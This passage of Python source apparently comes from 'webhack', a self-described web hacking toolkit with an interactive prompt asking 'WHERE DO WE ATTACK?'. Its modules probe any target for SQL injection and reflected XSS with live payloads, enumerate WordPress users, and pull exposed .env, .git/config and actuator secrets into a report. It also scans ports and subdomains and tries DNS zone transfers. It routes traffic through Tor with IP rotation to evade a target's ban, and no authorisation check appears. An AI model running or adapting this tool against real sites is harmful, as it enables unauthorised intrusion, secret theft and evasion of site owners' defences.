        url = base.rstrip("/") + "/" + p.lstrip("/")
        code, _, body, _ = await fetch(session, url, allow_redirects=False, module="wp", res=res)
        if looks_like_soft404(res, body): return
        if p == "wp-json/wp/v2/users" and code == 200:
            try:
                users = json.loads(body); slugs = [u.get("slug") for u in users if isinstance(u, dict)]
                res.add("wordpress", "medium", url, f"User enum: {len(slugs)}", ", ".join(slugs)[:300])
            except Exception: pass
        elif p == "xmlrpc.php" and code == 200: res.add("wordpress", "medium", url, "XML-RPC reachable")
        elif p == "wp-login.php" and code == 200: res.add("wordpress", "info", url, "Login live")
    await asyncio.gather(*(check(p) for p in WP_PATHS))
    if tel: tel.set_status("wp", "done")

async def module_methods(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("methods", "run")
    for m in ["OPTIONS", "TRACE", "PUT", "DELETE", "PATCH"]:
        code, hdr, _, _ = await fetch(session, base, method=m, module="methods", res=res)
        if code in (200, 201, 204) and m in ("PUT", "DELETE", "PATCH"):
            res.add("methods", "high", base, f"{m} accepted")
    if tel: tel.set_status("methods", "done")

async def module_auth(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("auth", "run")
    for p in ["/wp-admin/", "/admin/", "/administrator/"]:
        code, _, body, _ = await fetch(session, base.rstrip("/") + p, allow_redirects=False, module="auth", res=res)
        if code == 200 and not looks_like_soft404(res, body):
            res.add("auth", "high", base.rstrip("/") + p, "Admin panel accessible")
    if tel: tel.set_status("auth", "done")

async def module_injection(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("injection", "run")
    for payload in SQLI_PAYLOADS[:3]:
        url = base.rstrip("/") + f"/?id={up.quote(payload)}"
        code, _, body, dt = await fetch(session, url, module="injection", res=res)
        if code is None: continue
        if "SLEEP" in payload and dt > 2.5:
            res.add("sqli", "high", url, f"time-based delay={dt:.2f}s")
        for e in ["sql syntax", "mysql_fetch", "postgresql", "syntax error"]:
            if e in (body or "").lower(): res.add("sqli", "high", url, f"SQL error leak ({e})"); break
    for payload in XSS_PAYLOADS[:2]:
        url = base.rstrip("/") + f"/?q={up.quote(payload)}"
        code, _, body, _ = await fetch(session, url, module="injection", res=res)
        if payload in (body or ""): res.add("xss", "medium", url, "Reflected XSS", payload[:80]); break
    if tel: tel.set_status("injection", "done")

async def module_exploit(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("exploit", "run")
    await detect_soft404(session, base, res, module="exploit")
    for p, kind in [(".git/config", "git"), (".env", "env"), ("actuator/env", "spring"),
                    ("phpinfo.php", "phpinfo"), ("adminer.php", "dbpanel")]:
        code, _, body, _ = await fetch(session, base.rstrip("/") + "/" + p, module="exploit", res=res)
        if code == 200 and body and not looks_like_soft404(res, body):
            if kind == "git" and "[core]" in body:
                res.add("exploit", "critical", base.rstrip("/") + "/" + p, ".git/config exposed", body[:200])
            elif kind == "env" and "=" in body:
                res.add("exploit", "critical", base.rstrip("/") + "/" + p, ".env exposed", body[:200])
            elif kind == "spring" and "propertySources" in body:
                res.add("exploit", "critical", base.rstrip("/") + "/" + p, "actuator/env exposed", body[:200])
            elif kind == "phpinfo" and "phpinfo" in body.lower():
                res.add("exploit", "high", base.rstrip("/") + "/" + p, "phpinfo exposed")
            elif kind == "dbpanel" and any(k in body.lower() for k in ["adminer", "phpmyadmin"]):
                res.add("exploit", "high", base.rstrip("/") + "/" + p, "DB panel exposed")
    if tel: tel.set_status("exploit", "done")

async def module_cors(session, base, res):
    for origin in ["https://evil.com", "null"]:
        code, hdr, _, _ = await fetch(session, base, headers={"Origin": origin}, allow_redirects=True, module="cors", res=res)
        acao = hdr.get("Access-Control-Allow-Origin", "")
        if acao == origin or acao == "*":
            res.add("cors", "high" if acao == origin else "low", base, f"Permissive CORS ACAO={acao}")

def module_tls(host, port, res):
    tel = res.telemetry
    if tel: tel.set_status("tls", "run")
    if res.tor_enabled:
        if tel: tel.set_status("tls", "done")
        return
    try:
        ctx = ssl._create_unverified_context()
        with socket.create_connection((host, port), timeout=8) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as ss:
                res.add("tls", "info", f"{host}:{port}", f"TLS {ss.version()} {ss.cipher()}")
        if tel: tel.set_status("tls", "done")
    except Exception as e:
        res.add_error(f"TLS {host}:{port} -> {type(e).__name__}", "tls")
        if tel: tel.set_status("tls", "fail")

async def module_ports(host, res, ports):
    tel = res.telemetry
    if tel: tel.set_status("ports", "run")
    if res.tor_enabled:
        if tel: tel.set_status("ports", "done")
        return
    sem = asyncio.Semaphore(100)
    async def one(p):
        async with sem:
            try:
                r, w = await asyncio.wait_for(asyncio.open_connection(host, p), timeout=4)
                banner = ""
                try: banner = (await asyncio.wait_for(r.read(256), timeout=3)).decode(errors="ignore").strip()
                except asyncio.TimeoutError: pass
                w.close()
                res.port_info.append({"port": p, "open": True, "banner": banner})
                res.add("ports", "info", f"{host}:{p}", f"Open port {p} — {banner[:80]}")
            except Exception: pass
            if tel: tel.inc_req("ports")
    await asyncio.gather(*(one(p) for p in ports))
    if tel: tel.set_status("ports", "done")

async def module_subdomains(host, res):
    tel = res.telemetry
    if tel: tel.set_status("subdomains", "run")
    if not HAVE_DNS:
        if tel: tel.set_status("subdomains", "fail")
        return
    resolver = _dns_resolver.Resolver(); resolver.timeout = 3; resolver.lifetime = 3
    async def one(sub):
        fqdn = f"{sub}.{host}"
        try:
            ans = await asyncio.wait_for(
                asyncio.get_event_loop().run_in_executor(None, lambda: resolver.resolve(fqdn, "A")), timeout=5)
            ips = [r.address for r in ans]
            if ips: res.subdomains.add(fqdn); res.add("subdomains", "info", fqdn, f"A → {', '.join(ips)}")
        except Exception: pass
        if tel: tel.inc_req("subdomains")
    await asyncio.gather(*(one(s) for s in SUBDOMAIN_WORDLIST))
    if tel: tel.set_status("subdomains", "done")

async def module_axfr(host, res):
    tel = res.telemetry
    if tel: tel.set_status("dns", "run")
    if not HAVE_DNS:
        if tel: tel.set_status("dns", "fail")
        return
    try:
        resolver = _dns_resolver.Resolver(); resolver.timeout = 3; resolver.lifetime = 5
        try:
            ans = await asyncio.wait_for(
                asyncio.get_event_loop().run_in_executor(None, lambda: resolver.resolve(host, "NS")), timeout=6)
            for r in ans:
                try:
                    a = await asyncio.wait_for(
                        asyncio.get_event_loop().run_in_executor(None, lambda: resolver.resolve(str(r), "A")), timeout=4)
                    for x in a:
                        try:
                            z = await asyncio.wait_for(
                                asyncio.get_event_loop().run_in_executor(
                                    None, lambda: _dns_zone.from_xfr(_dns_query.xfr(x.address, host, timeout=4, lifetime=6))), timeout=10)
                            res.add("dns", "critical", f"{host} @ {x.address}", f"AXFR succeeded — {len(z.nodes)} records")
                            break
                        except Exception: pass
                except Exception: pass
        except Exception: res.notes.append("[dns] NS lookup timed out")
    except Exception as e: res.add_error(f"dns: {type(e).__name__}", "dns")
    finally:
        if tel: tel.inc_req("dns"); tel.set_status("dns", "done")

# ---------- orchestrator ----------
async def run_all(target, modules, ports, concurrency, show_progress=True,
                  use_tor=False, tor_rotate=0):
    global _tor_rotate_every, _tor_req_counter
    _tor_rotate_every = tor_rotate if tor_rotate > 0 else 0
    _tor_req_counter = 0
    res = Result(target=target)
    parsed = up.urlparse(target if "://" in target else "https://" + target)
    base = f"{parsed.scheme}://{parsed.netloc}"
    host = parsed.hostname or parsed.netloc
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    tel = Telemetry(show_progress, modules); tel.tor = use_tor
    res.telemetry = tel

    if use_tor:
        ok, state = await ensure_tor()
        if not ok: err("aborting"); sys.exit(3)
        if state == "fallback-direct":
            use_tor = False; tel.tor = False
            line("continuing on DIRECT IP", "warn")
        else: res.tor_enabled = True

    line("testing reachability...", "info")
    try:
        if HAVE_AIOHTTP:
            pre_conn = ProxyConnector.from_url(TOR_PROXY, rdns=True) if use_tor and HAVE_SOCKS else TCPConnector(ssl=False, limit=1)
            async with ClientSession(connector=pre_conn, timeout=ClientTimeout(total=15, connect=10)) as _ps:
                async with _ps.get(base, headers=BASE_HEADERS) as _r:
                    line(f"reachable — HTTP {_r.status}", "ok")
        else:
            code, _, _, _ = await fetch(None, base)
            if code is None: err("unreachable"); sys.exit(2)
            line(f"reachable — HTTP {code}", "ok")
    except Exception as _e:
        err(f"unreachable — {type(_e).__name__}")
        sys.exit(2)

    total = 1
    if "exposed" in modules: total += len(COMMON_PATHS) + 1
    if "wp" in modules: total += len(WP_PATHS) + 1
    if "methods" in modules: total += 5
    if "auth" in modules: total += 3
    if "injection" in modules: total += 5
    if "exploit" in modules: total += 6
    if "ports" in modules: total += len(ports)
    if "subdomains" in modules: total += len(SUBDOMAIN_WORDLIST)
    if "assets" in modules: total += 10
    if "browser" in modules: total += 20
    if "forms" in modules: total += 2
    if "tls" in modules: total += 1
    if "config" in modules: total += len(CONFIG_PATHS)
    if "apicheck" in modules: total += 40
    if "subpaths" in modules: total += 40
    tel.set_total(total)

    if HAVE_AIOHTTP:
        if use_tor and HAVE_SOCKS:
            try: connector = ProxyConnector.from_url(TOR_PROXY, rdns=True, limit=concurrency)
            except TypeError: connector = ProxyConnector.from_url(TOR_PROXY, rdns=True)
        else: connector = TCPConnector(ssl=False, limit=concurrency)
        async with ClientSession(connector=connector, timeout=ClientTimeout(total=TIMEOUT_SECS, connect=10)) as session:
            coros = []
            for m, fn in [
                ("fingerprint", lambda: module_fingerprint(session, base, res)),
                ("assets", lambda: module_assets(session, base, res)),
                ("browser", lambda: module_browser(session, base, res)),
                ("forms", lambda: module_forms(session, base, res)),
                ("exposed", lambda: module_exposed(session, base, res)),
                ("wp", lambda: module_wp(session, base, res)),
                ("methods", lambda: module_methods(session, base, res)),
                ("auth", lambda: module_auth(session, base, res)),
                ("injection", lambda: module_injection(session, base, res)),
                ("exploit", lambda: module_exploit(session, base, res)),
                ("headers", lambda: module_headers(session, base, res)),
                ("config", lambda: module_config(session, base, res)),
                ("subpaths", lambda: module_subpaths(session, base, res)),
            ]:
                if m in modules: tel.set_phase(m); coros.append(fn())
            if coros: await asyncio.gather(*coros, return_exceptions=True)
            if "apicheck" in modules:
                tel.set_phase("apicheck"); await module_apicheck(session, base, res)
    else:
        if "fingerprint" in modules: await module_fingerprint(None, base, res)
        if "assets" in modules: await module_assets(None, base, res)
        if "forms" in modules: await module_forms(None, base, res)
        if "exposed" in modules: await module_exposed(None, base, res)
        if "wp" in modules: await module_wp(None, base, res)
        if "methods" in modules: await module_methods(None, base, res)
        if "auth" in modules: await module_auth(None, base, res)
        if "exploit" in modules: await module_exploit(None, base, res)
        if "headers" in modules: await module_headers(None, base, res)
        if "config" in modules: await module_config(None, base, res)

    if "tls" in modules: tel.set_phase("tls"); module_tls(host, port, res)
    if "ports" in modules: tel.set_phase("ports"); await module_ports(host, res, ports)
    if "subdomains" in modules: tel.set_phase("subdomains"); await module_subdomains(host, res)
    if "dns" in modules: tel.set_phase("dns"); await module_axfr(host, res)
    tel.finish(); return res

# ---------- report rendering ----------
SEV_MEANING = {"critical": "CRITICAL — act now.", "high": "HIGH — serious problem.",
               "medium": "MEDIUM — worth fixing.", "low": "LOW — small issue.", "info": "INFO — no danger."}
CAT_MEANING = {
    "exposed": "Files open to public that should not be",
    "headers": "Browser safety headers are missing",
    "cookies": "Cookie safety flags missing",
    "wordpress": "WordPress-specific issues",
    "cors": "CORS sharing too open",
    "cve": "Known public bugs",
    "sqli": "SQL injection",
    "xss": "Cross-site scripting",
    "methods": "HTTP methods that should not be accepted",
    "auth": "Login and admin issues",
    "exploit": "Exposed secrets or admin panels",
    "tls": "Encryption and certificate info",
    "ports": "Open network ports",
    "subdomains": "Other names pointing to this server",
    "dns": "DNS zone-transfer test",
    "assets": "Theme, CSS, JS, fonts, images",
    "forms": "Forms on the site",
    "fingerprint": "Basic identification",
    "browser": "Rendered with headless Chromium",
    "config": "Config files exposed",
    "apicheck": "Reached API endpoints",
    "subpaths": "Paths discovered under the host",
}

def render_text(res):
    L = ["=" * 72, f" WEBHACK REPORT — {res.target}",
         f" generated: {time.strftime('%Y-%m-%d %H:%M:%S')}",
         f" platform:  {platform.system()} {platform.release()}", "=" * 72, "",
         "HOW TO READ THIS REPORT",
         "  Every finding has a severity: critical / high / medium / low / info.",
         "  Start at the top — critical first, then high, then down to info.", ""]
    if res.tor_enabled:
        L.append(f"ROUTING: via Tor — {res.tor_rotations} rotations"); L.append("")
    by_cat = {}
    for f in res.findings: by_cat.setdefault(f.category, []).append(f)
    order = ["critical", "high", "medium", "low", "info"]
    for cat in sorted(by_cat.keys(), key=lambda c: min(order.index(x.severity) for x in by_cat[c])):
        L.append("-" * 72)
        L.append(f"[{cat.upper()}]  {CAT_MEANING.get(cat, cat)}")
        L.append("-" * 72)
        for f in sorted(by_cat[cat], key=lambda x: order.index(x.severity)):
            L.append(f"  ({f.severity}) {SEV_MEANING.get(f.severity, '')}")
            L.append(f"    Where: {f.url}")
            L.append(f"    What:  {f.detail}")
            if f.evidence: L.append(f"    Proof: {f.evidence.replace(chr(10), ' ')[:200]}")
            L.append("")
    if res.browser.get("rendered"):
        L.append("-" * 72); L.append("[BROWSER]"); L.append("-" * 72)
        L.append(f"  Title: {res.browser['title']}")
        L.append(f"  Network: {len(res.browser['network_urls'])} requests")
        L.append(f"  API: {len(res.browser['api_endpoints'])}")
        for a in res.browser["api_endpoints"][:15]: L.append(f"    - {a}")
        L.append("")
    if res.configs:
        L.append("-" * 72); L.append("[CONFIG FILES]"); L.append("-" * 72)
        for c in res.configs: L.append(f"  {c['url']} ({c['len']} bytes)")
        L.append("")
    if res.subpaths:
        L.append("-" * 72); L.append("[SUBPATHS]"); L.append("-" * 72)
        for s in res.subpaths[:40]: L.append(f"  {s}")
        L.append("")
    if res.errors:
        L.append("-" * 72); L.append("[ERRORS]"); L.append("-" * 72)
        for e in res.errors: L.append(f"  ! {e}")
        L.append("")
    L.append("=" * 72)
    L.append(f"  END — {len(res.findings)} findings, {len(res.errors)} errors")
    L.append("=" * 72)
    return "\n".join(L)

def render_json(res):
    return json.dumps({
        "meta": {"target": res.target, "generated": time.strftime("%Y-%m-%d %H:%M:%S"),
                 "platform": platform.platform()},
        "tor": {"enabled": res.tor_enabled, "rotations": res.tor_rotations},
        "summary": {"findings": len(res.findings), "errors": len(res.errors),
                    "by_severity": {s: sum(1 for f in res.findings if f.severity == s)
                                    for s in ("critical", "high", "medium", "low", "info")}},
        "findings": [{"category": f.category, "severity": f.severity, "url": f.url,
                      "detail": f.detail, "evidence": f.evidence} for f in res.findings],
        "notes": res.notes, "errors": res.errors, "headers": res.headers,
        "ports": res.port_info, "subdomains": sorted(res.subdomains),
        "subpaths": res.subpaths, "configs": res.configs, "forms": res.forms,
        "browser": res.browser,
        "assets": {k: (sorted(v) if isinstance(v, set) else v) for k, v in res.assets.items()},
    }, indent=2)

def render_terminal(res):
    L = [T.c("═" * 72, T.CYAN), T.c(f" WEBHACK REPORT — {res.target}", T.B), T.c("═" * 72, T.CYAN)]
    by_cat = {}
    for f in res.findings: by_cat.setdefault(f.category, []).append(f)
    order = ["critical", "high", "medium", "low", "info"]
    for cat in sorted(by_cat.keys(), key=lambda c: min(order.index(x.severity) for x in by_cat[c])):
        L.append(""); L.append(T.c(f"▸ {cat.upper()} — {CAT_MEANING.get(cat, cat)}", T.CYAN + T.B))
        for f in sorted(by_cat[cat], key=lambda x: order.index(x.severity)):
            L.append(f"    {T.c('['+f.severity+']', T.sev(f.severity)+T.B)} {f.url}")
            L.append(f"        {f.detail}")
    if res.browser.get("rendered"):
        L.append(""); L.append(T.c("▸ BROWSER", T.CYAN + T.B))
        L.append(f"    title: {res.browser['title'] or '(empty)'}")
        L.append(f"    network: {len(res.browser['network_urls'])} req  |  api: {len(res.browser['api_endpoints'])}")
        for a in res.browser["api_endpoints"][:8]: L.append(f"    {T.c('api →', T.MAG)} {a}")
    if res.errors:
        L.append(""); L.append(T.c("▸ ERRORS", T.RED + T.B))
        for e in res.errors: L.append(f"    {T.c('✗', T.RED)} {e}")
    return "\n".join(L)

# ---------- input parsing ----------
def parse_ports(s):
    if not s or s.strip().lower() in ("default", "d", ""): s = DEFAULT_PORTS
    out = []
    for p in s.split(","):
        p = p.strip()
        if not p: continue
        if "-" in p:
            try: a, b = p.split("-", 1); out.extend(range(int(a), int(b) + 1))
            except ValueError: pass
        else:
            try: out.append(int(p))
            except ValueError: pass
    return out

def parse_modules(s):
    if not s or s.strip().lower() in ("0", "all", "a"): return list(ALL_MODULES)
    s = s.strip().lower()
    if s in ("quick", "q"): return list(QUICK_PRESET)
    if s in ("safe", "s"): return list(SAFE_PRESET)
    tokens = [t for t in re.split(r"[\s,]+", s) if t]
    mods = []
    for t in tokens:
        if t.isdigit():
            i = int(t)
            if 1 <= i <= len(ALL_MODULES): mods.append(ALL_MODULES[i - 1])
        elif t in ALL_MODULES: mods.append(t)
    return mods or list(ALL_MODULES)

def ask_tor():
    T.step_box(3, "TOR ROUTING?",
               "If the target banned your IP, route through Tor.\n"
               "Auto-starts Tor if installed. Rotation changes exit IP mid-scan.")
    print()
    if not HAVE_SOCKS:
        T.tag("warn", "aiohttp-socks missing"); return False, 0
    ans = input(T.c("  use tor? [y/N]: ", T.GRN)).strip().lower()
    if ans != "y": return False, 0
    rot = input(T.c("  rotate every N requests (enter = on-403 only): ", T.GRN)).strip()
    try: rotate = int(rot) if rot else 0
    except ValueError: rotate = 0
    return True, rotate

def ask_filename():
    T.step_box(5, "WHERE SHOULD THE REPORT BE SAVED?",
               "Type a filename, or Enter for default. Full path OK.")
    print()
    while True:
        name = input(T.c("  file > ", T.GRN)).strip()
        if not name: name = "webhack_report.txt"
        if not os.path.isabs(name): name = os.path.join(os.getcwd(), name)
        try:
            os.makedirs(os.path.dirname(name), exist_ok=True)
            return name
        except Exception as e: T.tag("err", f"cannot use path: {e}")

def ask_format():
    T.step_box(6, "REPORT FORMAT", "text = human readable   json = machine readable")
    print()
    fmt = input(T.c("  format (text/json) > ", T.GRN)).strip().lower() or "text"
    return "json" if fmt == "json" else "text"

def boot_animation():
    if not T.enabled: return
    frames = ["[·      ]", "[··     ]", "[···    ]", "[····   ]", "[·····  ]", "[······ ]", "[·······]"]
    for f in frames:
        sys.stdout.write("\r" + T.c("  webhack boot " + f, T.CYAN))
        sys.stdout.flush()
        time.sleep(0.12)
    sys.stdout.write("\r" + " " * 60 + "\r")
    sys.stdout.flush()

def interactive_flow():
    boot_animation()
    if T.enabled:
        print(T.c(WORDMARK, T.CYAN + T.B))
        print(T.c("  " + "─" * 66, T.DIM))
        print(T.c("  single-file web security toolkit   ·   v10.0", T.GRY))
        print(T.c("  platform: " + platform.system() + " · " + ("WSL" if IS_WSL else platform.machine()), T.DIM))
        print(T.c("  " + "─" * 66, T.DIM))
    else:
        print("webhack v10.0")
    print()
    T.step_box(1, "WHERE DO WE ATTACK?", "Example: www.example.com  or  https://example.com")
    while True:
        t = input(T.c("  target > ", T.GRN)).strip()
        if t: break
        T.tag("warn", "you must type something")
    if "://" not in t: t = "https://" + t
    target = t

    print()
    T.step_box(2, "WHAT SHOULD WE DO?", "Pick by number, or type a preset")
    for i, m in enumerate(ALL_MODULES, 1):
        print(f"    {T.c(str(i).rjust(2), T.CYAN)}. {m}")
    print()
    print(f"    {T.c('0', T.GRN)} = all    {T.c('q', T.GRN)} = quick    {T.c('s', T.GRN)} = safe")
    modules = parse_modules(input(T.c("  modules > ", T.GRN)).strip())
    T.tag("ok", f"Selected {len(modules)} module(s): {', '.join(modules)}")

    use_tor, tor_rotate = ask_tor()

    T.step_box(4, "WHICH PORTS?",
               "Only used if 'ports' module selected. Enter = default.\n"
               f"Default: {DEFAULT_PORTS}")
    ports = parse_ports(input(T.c("  ports > ", T.GRN)).strip())

    filename = ask_filename()
    fmt = ask_format()

    T.head(f"RUN — {target}")
    T.kv("target", target); T.kv("modules", ", ".join(modules))
    T.kv("ports", f"{len(ports)} ports")
    T.kv("tor", f"YES (rotate every {tor_rotate})" if use_tor and tor_rotate else
          ("YES (auto-rotate on block)" if use_tor else "NO — direct IP"))
    T.kv("report", f"{filename}  ({fmt})")
    T.sep()

    if "browser" in modules:
        if not HAVE_BROWSER or not shutil.which("node"):
            line("browser module selected — installing node + playwright + chromium...", "info")
            if not bootstrap_for_browser():
                line("browser module will be skipped (could not install deps)", "warn")

    try:
        res = asyncio.run(run_all(target, modules, ports, 60, show_progress=True,
                                  use_tor=use_tor, tor_rotate=tor_rotate))
    except KeyboardInterrupt:
        line("stopped by user", "warn"); return
    except SystemExit: return
    except Exception as e:
        err(f"Fatal: {type(e).__name__}: {e}"); traceback.print_exc(); return
    print()
    print(render_terminal(res))
    try:
        out = render_json(res) if fmt == "json" else render_text(res)
        with open(filename, "w", encoding="utf-8") as f: f.write(out)
        print()
        line(f"report written: {filename}", "ok")
    except Exception as e:
        err(f"could not write report: {type(e).__name__}: {e}")

def main():
    if len(sys.argv) >= 2 and sys.argv[1] == "start":
        interactive_flow(); return
    ap = argparse.ArgumentParser(
        prog="webhack.py",
        description="webhack v10 — cross-platform web hacking toolkit\n"
                    "commands:\n  start         interactive flow\n  run <target>  direct run\n  list          list modules\n")
    sub = ap.add_subparsers(dest="cmd")
    sub.add_parser("start", help="interactive flow")
    rp = sub.add_parser("run", help="non-interactive run")
    rp.add_argument("target")
    rp.add_argument("--modules", default="all")
    rp.add_argument("--ports", default=DEFAULT_PORTS)
    rp.add_argument("--concurrency", type=int, default=60)
    rp.add_argument("--output", default="")
    rp.add_argument("--format", default="text", choices=["text", "json"])
    rp.add_argument("--quick", action="store_true")
    rp.add_argument("--safe", action="store_true")
    rp.add_argument("--no-progress", action="store_true")
    rp.add_argument("--tor", action="store_true")
    rp.add_argument("--tor-rotate", type=int, default=0)
    sub.add_parser("list", help="list modules")
    args = ap.parse_args()
    if args.cmd in ("list", None):
        print("available modules:")
        for m in ALL_MODULES: print("  -", m)
        print(f"\npresets:\n  quick: {','.join(QUICK_PRESET)}\n  safe:  {','.join(SAFE_PRESET)}")
        sys.exit(0)
    if args.cmd == "run":
        if args.quick: modules = list(QUICK_PRESET)
        elif args.safe: modules = list(SAFE_PRESET)
        else: modules = parse_modules(args.modules)
        if "browser" in modules and (not HAVE_BROWSER or not shutil.which("node")):
            line("browser selected — installing node + playwright + chromium...", "info")
            bootstrap_for_browser()
        try:
            res = asyncio.run(run_all(args.target, modules, parse_ports(args.ports),
                                      args.concurrency, show_progress=not args.no_progress,
                                      use_tor=args.tor, tor_rotate=args.tor_rotate))
        except KeyboardInterrupt:
            line("stopped", "warn"); return
        except SystemExit: return
        print(render_terminal(res))
        out = render_json(res) if args.format == "json" else render_text(res)
        fname = args.output or f"webhack_report_{up.urlparse(args.target).hostname or 'target'}.{args.format}"
        with open(fname, "w", encoding="utf-8") as f: f.write(out)
        line(f"report written: {fname}", "ok")

if __name__ == "__main__":
    main()